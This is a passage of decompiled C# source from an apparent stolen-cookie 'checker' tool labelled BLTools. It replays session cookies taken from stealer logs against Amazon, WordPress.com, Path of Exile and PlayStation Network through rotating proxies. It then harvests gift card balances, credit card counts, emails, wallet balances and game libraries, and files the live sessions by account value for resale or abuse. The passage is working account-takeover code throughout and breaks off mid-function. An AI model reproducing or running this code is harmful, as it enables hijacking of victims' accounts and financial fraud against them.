									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text7,
										"\\Orders\\[",
										giftcardbalance,
										"] [",
										ordersnum.ToString(),
										" orders] [",
										cccount.ToString(),
										" CC] [",
										text2.Remove(text2.Length - 1),
										"] [",
										giftscnt.ToString(),
										" gifts] [",
										num22.ToString(),
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										text5,
										"\r\nDomain: ",
										CS$<>8__locals1.country,
										" - ",
										domen,
										" | GiftCard Balance: ",
										giftcardbalance,
										" | Orders: ",
										ordersnum.ToString(),
										"\r\n-----CreditCards (",
										cccount.ToString(),
										")-----\r\n",
										text8,
										"-----Purchased Gifts (",
										giftscnt.ToString(),
										")-----\r\n",
										text9,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (cccount > 0)
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text7 + "\\CreditCards.txt", string.Concat(new string[]
									{
										link,
										text5,
										"\r\nDomain: ",
										CS$<>8__locals1.country,
										" - ",
										domen,
										" | GiftCard Balance: ",
										giftcardbalance,
										" | Orders: ",
										ordersnum.ToString(),
										"\r\n-----CreditCards (",
										cccount.ToString(),
										")-----\r\n",
										text8,
										"-----Purchased Gifts (",
										giftscnt.ToString(),
										")-----\r\n",
										text9,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text7 + "\\CreditCards\\"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text7 + "\\CreditCards\\");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text7,
										"\\CreditCards\\[",
										giftcardbalance,
										"] [",
										ordersnum.ToString(),
										" orders] [",
										cccount.ToString(),
										" CC] [",
										text2.Remove(text2.Length - 1),
										"] [",
										giftscnt.ToString(),
										" gifts] [",
										num22.ToString(),
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										text5,
										"\r\nDomain: ",
										CS$<>8__locals1.country,
										" - ",
										domen,
										" | GiftCard Balance: ",
										giftcardbalance,
										" | Orders: ",
										ordersnum.ToString(),
										"\r\n-----CreditCards (",
										cccount.ToString(),
										")-----\r\n",
										text8,
										"-----Purchased Gifts (",
										giftscnt.ToString(),
										")-----\r\n",
										text9,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								else
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text7 + "\\NoCreditCards.txt", string.Concat(new string[]
									{
										link,
										text5,
										"\r\nDomain: ",
										CS$<>8__locals1.country,
										" - ",
										domen,
										" | GiftCard Balance: ",
										giftcardbalance,
										" | Orders: ",
										ordersnum.ToString(),
										"\r\n-----CreditCards (",
										cccount.ToString(),
										")-----\r\n",
										text8,
										"-----Purchased Gifts (",
										giftscnt.ToString(),
										")-----\r\n",
										text9,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
							}
							num23 = this.cookiesCounter;
							this.cookiesCounter = num23 + 1;
							num23 = this.valideCounter;
							this.valideCounter = num23 + 1;
							num23 = this.amazonCounter;
							this.amazonCounter = num23 + 1;
							result = "true";
							break;
						}
						if (!text4.Contains("/ref=cs_503_link") || !text4.Contains("/dogsofamazon/ref=cs_503_d"))
						{
							num23 = this.cookiesCounter;
							this.cookiesCounter = num23 + 1;
							result = "false";
							break;
						}
						num23 = this.errorCounter;
						this.errorCounter = num23 + 1;
						if (num == this.errcount)
						{
							num23 = this.cookiesCounter;
							this.cookiesCounter = num23 + 1;
							result = "false";
							break;
						}
						num23 = num;
						num = num23 + 1;
						if (proxy != "")
						{
							proxy = this.proxyList[MainWindow.Random.Next(0, this.proxyList.Count)];
						}
					}
				}
				catch (HttpException ex)
				{
					int num23;
					if (ex.Status.ToString().Contains("Status code: 401") || ex.Status.ToString().Contains("Status code: 413") || ex.Status.ToString().Contains("Status code: 403"))
					{
						num23 = this.cookiesCounter;
						this.cookiesCounter = num23 + 1;
						result = "false";
						break;
					}
					num23 = this.errorCounter;
					this.errorCounter = num23 + 1;
					if (num == this.errcount)
					{
						num23 = this.cookiesCounter;
						this.cookiesCounter = num23 + 1;
						result = "false";
						break;
					}
					num23 = num;
					num = num23 + 1;
					if (proxy != "")
					{
						proxy = this.proxyList[MainWindow.Random.Next(0, this.proxyList.Count)];
					}
				}
			}
			return result;
		}

		// Token: 0x0600002A RID: 42 RVA: 0x00022ED4 File Offset: 0x000210D4
		private string WordPressChecker(string link, string proxy, string folder, string filename, string foldercopy, string foldername)
		{
			int num = 0;
			string result;
			for (;;)
			{
				try
				{
					using (HttpRequest httpRequest = new HttpRequest())
					{
						switch (MainWindow.GT)
						{
						case MainWindow.GetType.HTTP:
						{
							string[] array = proxy.Split(new char[]
							{
								':'
							});
							HttpProxyClient httpProxyClient = HttpProxyClient.Parse(array[0] + ":" + array[1]);
							if (this.upproxy)
							{
								httpProxyClient.Username = array[2];
								httpProxyClient.Password = array[3];
							}
							httpRequest.Proxy = httpProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS4:
						{
							string[] array2 = proxy.Split(new char[]
							{
								':'
							});
							Socks4ProxyClient socks4ProxyClient = Socks4ProxyClient.Parse(array2[0] + ":" + array2[1]);
							if (this.upproxy)
							{
								socks4ProxyClient.Username = array2[2];
								socks4ProxyClient.Password = array2[3];
							}
							httpRequest.Proxy = socks4ProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS5:
						{
							string[] array3 = proxy.Split(new char[]
							{
								':'
							});
							Socks5ProxyClient socks5ProxyClient = Socks5ProxyClient.Parse(array3[0] + ":" + array3[1]);
							if (this.upproxy)
							{
								socks5ProxyClient.Username = array3[2];
								socks5ProxyClient.Password = array3[3];
							}
							httpRequest.Proxy = socks5ProxyClient;
							break;
						}
						}
						httpRequest.ConnectTimeout = this.timeoutcnt;
						string[] source = Alphaleonis.Win32.Filesystem.File.ReadAllLines(link);
						if (this.ck)
						{
							source = (from x in source
							select x + "\t").ToArray<string>();
						}
						if (this.soft)
						{
							httpRequest.Cookies = new CookieDictionary(false);
							httpRequest.SslProtocols = SslProtocols.Tls12;
							httpRequest.KeepAlive = true;
							httpRequest.IgnoreProtocolErrors = true;
							httpRequest.UserAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/97.0.4692.71 Safari/537.36";
						}
						string text = string.Empty;
						if (this.soft)
						{
							foreach (string text2 in source.Distinct<string>())
							{
								try
								{
									if (text2.Contains("\t") && text2.Contains(".") && text2.Contains("/") && text2.Split(new char[]
									{
										'\t'
									})[0].Contains("wordpress.com") && !httpRequest.Cookies.ContainsKey(text2.Split(new char[]
									{
										'\t'
									})[5]))
									{
										httpRequest.Cookies.Add(text2.Split(new char[]
										{
											'\t'
										})[5], text2.Split(new char[]
										{
											'\t'
										})[6]);
										if (MainWindow.wordpress_t)
										{
											double num2 = this.ConvertToUnixTimestamp(this.timestp);
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												num2.ToString(),
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
										else
										{
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[4],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
									}
								}
								catch (Exception)
								{
								}
							}
						}
						if (!httpRequest.Cookies.ToString().Contains("wordpress_logged_in"))
						{
							result = "false";
							break;
						}
						httpRequest.AllowAutoRedirect = true;
						httpRequest.AddHeader(HttpHeader.Accept, "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8");
						string text3 = httpRequest.Get("https://wordpress.com/stats/day", null).ToString();
						if (text3.Contains("\"site_count\":"))
						{
							string text4 = this.resfold + "\\WordPress";
							if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4))
							{
								Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4);
							}
							string site = MainWindow.Pars(text3, "\"site_count\":", ",", 0);
							string primary = string.Empty;
							if (site == "0")
							{
								primary = "Site Not Found";
							}
							else
							{
								primary = MainWindow.Pars(text3, "\"primary_blog_url\":\"", "\"", 0);
							}
							string str = string.Empty;
							if (text3.Contains("\"email\":\""))
							{
								str = MainWindow.Pars(text3, "\"email\":\"", "\"", 0);
							}
							else
							{
								str = "Not Found";
							}
							if (this.soft)
							{
								if (site == "0")
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\NoSites.txt", string.Concat(new string[]
									{
										link,
										"\r\nEmail: ",
										Regex.Unescape(str),
										" | Sites: ",
										site,
										" | Primary Site: ",
										Regex.Unescape(primary),
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								else
								{
									base.Dispatcher.BeginInvoke(new MethodInvoker(delegate()
									{
										System.Windows.Controls.TextBox textBox = this.textBox11;
										textBox.Text = string.Concat(new string[]
										{
											textBox.Text,
											"[WordPress] : Sites: ",
											site,
											" | Primary Site: ",
											Regex.Unescape(primary),
											"\r\n"
										});
									}), Array.Empty<object>());
									if (MainWindow.wordpress_sfl)
									{
										this.DirectoryCopy(foldercopy.Replace(foldername, "\\" + folder), string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\[BLTools] Full Logs\\[",
											site,
											" sites] ",
											folder
										}));
										string text5 = string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\[BLTools] Full Logs\\[",
											site,
											" sites] ",
											folder,
											"\\[BLTools] CheCkeR"
										});
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(text5))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(text5);
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											text5,
											"\\",
											site,
											" sites [",
											Regex.Unescape(str),
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nEmail: ",
											Regex.Unescape(str),
											" | Sites: ",
											site,
											" | Primary Site: ",
											Regex.Unescape(primary),
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
										Alphaleonis.Win32.Filesystem.File.AppendAllText(text5 + "\\cookies_" + Regex.Unescape(str) + ".txt", text);
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Sites.txt", string.Concat(new string[]
									{
										link,
										"\r\nEmail: ",
										Regex.Unescape(str),
										" | Sites: ",
										site,
										" | Primary Site: ",
										Regex.Unescape(primary),
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\Sites\\"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\Sites\\");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text4,
										"\\Sites\\",
										site,
										" sites [",
										Regex.Unescape(str),
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nEmail: ",
										Regex.Unescape(str),
										" | Sites: ",
										site,
										" | Primary Site: ",
										Regex.Unescape(primary),
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								string text6 = this.resfold + "\\WordPress Cookies";
								if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text6))
								{
									Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text6);
								}
								Alphaleonis.Win32.Filesystem.File.WriteAllText(string.Concat(new string[]
								{
									this.PathToFolder,
									"\\",
									text6,
									"\\[",
									site,
									" sites] [",
									Regex.Unescape(str),
									"].txt"
								}), text);
							}
							this.cookiesCounter++;
							this.valideCounter++;
							this.wordpressCounter++;
							result = "true";
							break;
						}
						this.cookiesCounter++;
						result = "false";
						break;
					}
				}
				catch (HttpException ex)
				{
					if (ex.Status.ToString().Contains("Status code: 401") || ex.Status.ToString().Contains("Status code: 413") || ex.Status.ToString().Contains("Status code: 403"))
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					this.errorCounter++;
					if (num == this.errcount)
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					num++;
					if (proxy != "")
					{
						proxy = this.proxyList[MainWindow.Random.Next(0, this.proxyList.Count)];
					}
				}
			}
			return result;
		}

		// Token: 0x0600002B RID: 43 RVA: 0x00023AB0 File Offset: 0x00021CB0
		private string PathofexileChecker(string link, string proxy, string folder, string filename, string foldercopy, string foldername)
		{
			int num = 0;
			string result;
			for (;;)
			{
				try
				{
					using (HttpRequest httpRequest = new HttpRequest())
					{
						switch (MainWindow.GT)
						{
						case MainWindow.GetType.HTTP:
						{
							string[] array = proxy.Split(new char[]
							{
								':'
							});
							HttpProxyClient httpProxyClient = HttpProxyClient.Parse(array[0] + ":" + array[1]);
							if (this.upproxy)
							{
								httpProxyClient.Username = array[2];
								httpProxyClient.Password = array[3];
							}
							httpRequest.Proxy = httpProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS4:
						{
							string[] array2 = proxy.Split(new char[]
							{
								':'
							});
							Socks4ProxyClient socks4ProxyClient = Socks4ProxyClient.Parse(array2[0] + ":" + array2[1]);
							if (this.upproxy)
							{
								socks4ProxyClient.Username = array2[2];
								socks4ProxyClient.Password = array2[3];
							}
							httpRequest.Proxy = socks4ProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS5:
						{
							string[] array3 = proxy.Split(new char[]
							{
								':'
							});
							Socks5ProxyClient socks5ProxyClient = Socks5ProxyClient.Parse(array3[0] + ":" + array3[1]);
							if (this.upproxy)
							{
								socks5ProxyClient.Username = array3[2];
								socks5ProxyClient.Password = array3[3];
							}
							httpRequest.Proxy = socks5ProxyClient;
							break;
						}
						}
						httpRequest.ConnectTimeout = this.timeoutcnt;
						string[] source = Alphaleonis.Win32.Filesystem.File.ReadAllLines(link);
						if (this.ck)
						{
							source = (from x in source
							select x + "\t").ToArray<string>();
						}
						if (this.soft)
						{
							httpRequest.Cookies = new CookieDictionary(false);
							httpRequest.SslProtocols = SslProtocols.Tls12;
							httpRequest.KeepAlive = true;
							httpRequest.IgnoreProtocolErrors = true;
							httpRequest.UserAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/97.0.4692.71 Safari/537.36";
						}
						string text = string.Empty;
						if (this.soft)
						{
							foreach (string text2 in source.Distinct<string>())
							{
								try
								{
									if (text2.Contains("\t") && text2.Contains(".") && text2.Contains("/") && text2.Split(new char[]
									{
										'\t'
									})[0].Contains("pathofexile.com") && !httpRequest.Cookies.ContainsKey(text2.Split(new char[]
									{
										'\t'
									})[5]))
									{
										httpRequest.Cookies.Add(text2.Split(new char[]
										{
											'\t'
										})[5], text2.Split(new char[]
										{
											'\t'
										})[6]);
										if (MainWindow.poe_t)
										{
											double num2 = this.ConvertToUnixTimestamp(this.timestp);
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												num2.ToString(),
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
										else
										{
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[4],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
									}
								}
								catch (Exception)
								{
								}
							}
						}
						if (!httpRequest.Cookies.ToString().Contains("POESESSID"))
						{
							result = "false";
							break;
						}
						httpRequest.AddHeader(HttpHeader.Accept, "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8");
						string text3 = httpRequest.Get("https://www.pathofexile.com/my-account", null).ToString();
						if (text3.Contains("<span class=\"statusItem loggedInStatus\">") || text3.Contains("href=\"/logout\">"))
						{
							string text4 = this.resfold + "\\PathOfExile";
							if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4))
							{
								Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4);
							}
							string coins = MainWindow.Pars(text3, "<span class=\"amount shopCurrentCoinValue account\">", "<", 0);
							string text5 = MainWindow.Pars(text3, "\"name\":\"", "\"", 0);
							string points = MainWindow.Pars(text3, "<div class=\"profile-box seasons\">", "<div class=\"showcase-message\">", 0);
							points = MainWindow.Pars(points, "<div class=\"info\">", "</div>", 0).Trim();
							string challenge = MainWindow.Pars(text3, "<div class=\"profile-box achievements\">", "<div class=\"profile-box seasons\">", 0);
							string[] array4 = challenge.Substrings("<div class=\"info\">", "<", StringComparison.Ordinal);
							challenge = array4[0].Trim();
							string achievements = array4[1].Trim();
							string level = MainWindow.Pars(text3, "\"level\":", ",", 0) + " " + MainWindow.Pars(text3, "\"class\":\"", "\"", 0);
							string league = MainWindow.Pars(text3, "\"league\":\"", "\"", 0);
							if (this.soft)
							{
								if (!(coins == "0") || !challenge.Contains("0/40") || !achievements.Contains("0/123") || !(points == "0"))
								{
									base.Dispatcher.BeginInvoke(new MethodInvoker(delegate()
									{
										System.Windows.Controls.TextBox textBox = this.textBox11;
										textBox.Text = string.Concat(new string[]
										{
											textBox.Text,
											"[PathOfExile] : Balance: ",
											coins,
											" | ",
											points,
											" | ",
											challenge,
											" | ",
											achievements,
											" | Level: ",
											level,
											" | League: ",
											league,
											"\r\n"
										});
									}), Array.Empty<object>());
									if (MainWindow.poe_sfl)
									{
										this.DirectoryCopy(foldercopy.Replace(foldername, "\\" + folder), string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\[BLTools] Full Logs\\[",
											coins,
											"] ",
											folder
										}));
										string text6 = string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\[BLTools] Full Logs\\[",
											coins,
											"] ",
											folder,
											"\\[BLTools] CheCkeR"
										});
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(text6))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(text6);
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											text6,
											"\\",
											coins,
											" coins [",
											text5,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nBalance: ",
											coins,
											" | ",
											points,
											" | ",
											challenge,
											" | ",
											achievements,
											" | Level: ",
											level,
											" | League: ",
											league,
											" | Profile: https://www.pathofexile.com/account/view-profile/",
											text5,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
										Alphaleonis.Win32.Filesystem.File.AppendAllText(text6 + "\\cookies_" + text5 + ".txt", text);
									}
								}
								string text7 = this.resfold + "\\PathOfExile Cookies";
								if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text7))
								{
									Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text7);
								}
								Alphaleonis.Win32.Filesystem.File.WriteAllText(string.Concat(new string[]
								{
									this.PathToFolder,
									"\\",
									text7,
									"\\[",
									coins,
									" coins] [",
									text5,
									"].txt"
								}), text);
								if (coins == "0")
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\NoBalance.txt", string.Concat(new string[]
									{
										link,
										"\r\nBalance: ",
										coins,
										" | ",
										points,
										" | ",
										challenge,
										" | ",
										achievements,
										" | Level: ",
										level,
										" | League: ",
										league,
										" | Profile: https://www.pathofexile.com/account/view-profile/",
										text5,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								else
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Balance.txt", string.Concat(new string[]
									{
										link,
										"\r\nBalance: ",
										coins,
										" | ",
										points,
										" | ",
										challenge,
										" | ",
										achievements,
										" | Level: ",
										level,
										" | League: ",
										league,
										" | Profile: https://www.pathofexile.com/account/view-profile/",
										text5,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\Balance\\"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\Balance\\");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text4,
										"\\Balance\\",
										coins,
										" coins [",
										text5,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nBalance: ",
										coins,
										" | ",
										points,
										" | ",
										challenge,
										" | ",
										achievements,
										" | Level: ",
										level,
										" | League: ",
										league,
										" | Profile: https://www.pathofexile.com/account/view-profile/",
										text5,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
							}
							this.cookiesCounter++;
							this.valideCounter++;
							this.poeCounter++;
							result = "true";
							break;
						}
						this.cookiesCounter++;
						result = "false";
						break;
					}
				}
				catch (HttpException ex)
				{
					if (ex.Status.ToString().Contains("Status code: 401") || ex.Status.ToString().Contains("Status code: 413") || ex.Status.ToString().Contains("Status code: 403"))
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					this.errorCounter++;
					if (num == this.errcount)
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					num++;
					if (proxy != "")
					{
						proxy = this.proxyList[MainWindow.Random.Next(0, this.proxyList.Count)];
					}
				}
			}
			return result;
		}

		// Token: 0x0600002C RID: 44 RVA: 0x00024864 File Offset: 0x00022A64
		private string PSNChecker(string link, string proxy, string folder, string filename, string foldercopy, string foldername)
		{
			int num = 0;
			string result;
			for (;;)
			{
				try
				{
					using (HttpRequest httpRequest = new HttpRequest())
					{
						switch (MainWindow.GT)
						{
						case MainWindow.GetType.HTTP:
						{
							string[] array = proxy.Split(new char[]
							{
								':'
							});
							HttpProxyClient httpProxyClient = HttpProxyClient.Parse(array[0] + ":" + array[1]);
							if (this.upproxy)
							{
								httpProxyClient.Username = array[2];
								httpProxyClient.Password = array[3];
							}
							httpRequest.Proxy = httpProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS4:
						{
							string[] array2 = proxy.Split(new char[]
							{
								':'
							});
							Socks4ProxyClient socks4ProxyClient = Socks4ProxyClient.Parse(array2[0] + ":" + array2[1]);
							if (this.upproxy)
							{
								socks4ProxyClient.Username = array2[2];
								socks4ProxyClient.Password = array2[3];
							}
							httpRequest.Proxy = socks4ProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS5:
						{
							string[] array3 = proxy.Split(new char[]
							{
								':'
							});
							Socks5ProxyClient socks5ProxyClient = Socks5ProxyClient.Parse(array3[0] + ":" + array3[1]);
							if (this.upproxy)
							{
								socks5ProxyClient.Username = array3[2];
								socks5ProxyClient.Password = array3[3];
							}
							httpRequest.Proxy = socks5ProxyClient;
							break;
						}
						}
						httpRequest.ConnectTimeout = this.timeoutcnt;
						string[] source = Alphaleonis.Win32.Filesystem.File.ReadAllLines(link);
						if (this.ck)
						{
							source = (from x in source
							select x + "\t").ToArray<string>();
						}
						if (this.soft)
						{
							httpRequest.Cookies = new CookieDictionary(false);
							httpRequest.SslProtocols = SslProtocols.Tls12;
							httpRequest.KeepAlive = true;
							httpRequest.IgnoreProtocolErrors = true;
							httpRequest.UserAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/97.0.4692.71 Safari/537.36";
						}
						string text = string.Empty;
						if (this.soft)
						{
							foreach (string text2 in source.Distinct<string>())
							{
								try
								{
									if (text2.Contains("\t") && text2.Contains(".") && text2.Contains("/") && (text2.Split(new char[]
									{
										'\t'
									})[0].Contains("playstation.com") || text2.Split(new char[]
									{
										'\t'
									})[0].Contains("sony.com") || text2.Split(new char[]
									{
										'\t'
									})[0].Contains("sonyentertainmentnetwork.com")) && !httpRequest.Cookies.ContainsKey(text2.Split(new char[]
									{
										'\t'
									})[5]))
									{
										httpRequest.Cookies.Add(text2.Split(new char[]
										{
											'\t'
										})[5], text2.Split(new char[]
										{
											'\t'
										})[6]);
										if (MainWindow.psn_t)
										{
											double num2 = this.ConvertToUnixTimestamp(this.timestp);
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												num2.ToString(),
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
										else
										{
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[4],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
									}
								}
								catch (Exception)
								{
								}
							}
						}
						if (!httpRequest.Cookies.ContainsKey("pdccws_p"))
						{
							result = "false";
							break;
						}
						httpRequest.AddHeader(HttpHeader.Accept, "*/*");
						httpRequest.AddField("X-Platform", "CHIHIRO");
						string text3 = httpRequest.Get("https://web.np.playstation.com/api/graphql/v1/transact/wallets", null).ToString();
						if (text3.Contains("\"currentAmount\":"))
						{
							string text4 = this.resfold + "\\PSN";
							if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4))
							{
								Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4);
							}
							string balance = MainWindow.Pars(text3, "\"currentAmount\":", ",", 0);
							balance = this.delim(balance);
							string cur = MainWindow.Pars(text3, "\"currencyCode\":\"", "\"", 0);
							string pass = MainWindow.Pars(text3, "\"commercePasswordFlag\":", "}", 0);
							text3 = httpRequest.Get("https://web.np.playstation.com/api/graphql/v1/op?operationName=oracleUserProfileRetrieve&variables=%7B%7D&extensions=%7B%22persistedQuery%22%3A%7B%22version%22%3A1%2C%22sha256Hash%22%3A%226030dbc8620ff861490c5d46d4c644fcfe0f4feb7abbced7bc92f2944373ff48%22%7D%7D", null).ToString();
							string psplus = MainWindow.Pars(text3, "\"isPsPlusMember\":", ",", 0);
							httpRequest.AddHeader("X-PSN-App-Ver", "my-playstation/0.1.0-20211103202747-1-ge771b03b-e771b03b346a3fd933cbf2e5a38a176334bf03b9");
							httpRequest.AddField("X-PSN-Correlation-Id", "bc5ddd20-016a-4b62-b6c6-886984652033");
							httpRequest.AddField("X-PSN-Request-Id", "3b17b056-b870-486f-a09b-68aaafaf9a6d");
							text3 = httpRequest.Get("https://web.np.playstation.com/api/graphql/v1/op?operationName=getPurchasedGameList&variables=%7B%22isActive%22%3Atrue%2C%22platform%22%3A%5B%22ps4%22%2C%22ps5%22%5D%2C%22size%22%3A24%2C%22start%22%3A0%2C%22sortBy%22%3A%22ACTIVE_DATE%22%2C%22sortDirection%22%3A%22desc%22%2C%22subscriptionService%22%3A%22NONE%22%7D&extensions=%7B%22persistedQuery%22%3A%7B%22version%22%3A1%2C%22sha256Hash%22%3A%222c045408b0a4d0264bb5a3edfed4efd49fb4749cf8d216be9043768adff905e2%22%7D%7D", null).ToString();
							string games = MainWindow.Pars(text3, "\"totalCount\":", "}", 0);
							if (this.soft)
							{
								if (!(balance == "0.00") || !(games == "0") || !(psplus == "false"))
								{
									base.Dispatcher.BeginInvoke(new MethodInvoker(delegate()
									{
										System.Windows.Controls.TextBox textBox = this.textBox11;
										textBox.Text = string.Concat(new string[]
										{
											textBox.Text,
											"[PSN] : Balance: ",
											balance,
											" ",
											cur,
											" | Games: ",
											games,
											" | PSPlus: ",
											psplus,
											" | Ask for a password when Paying: ",
											pass,
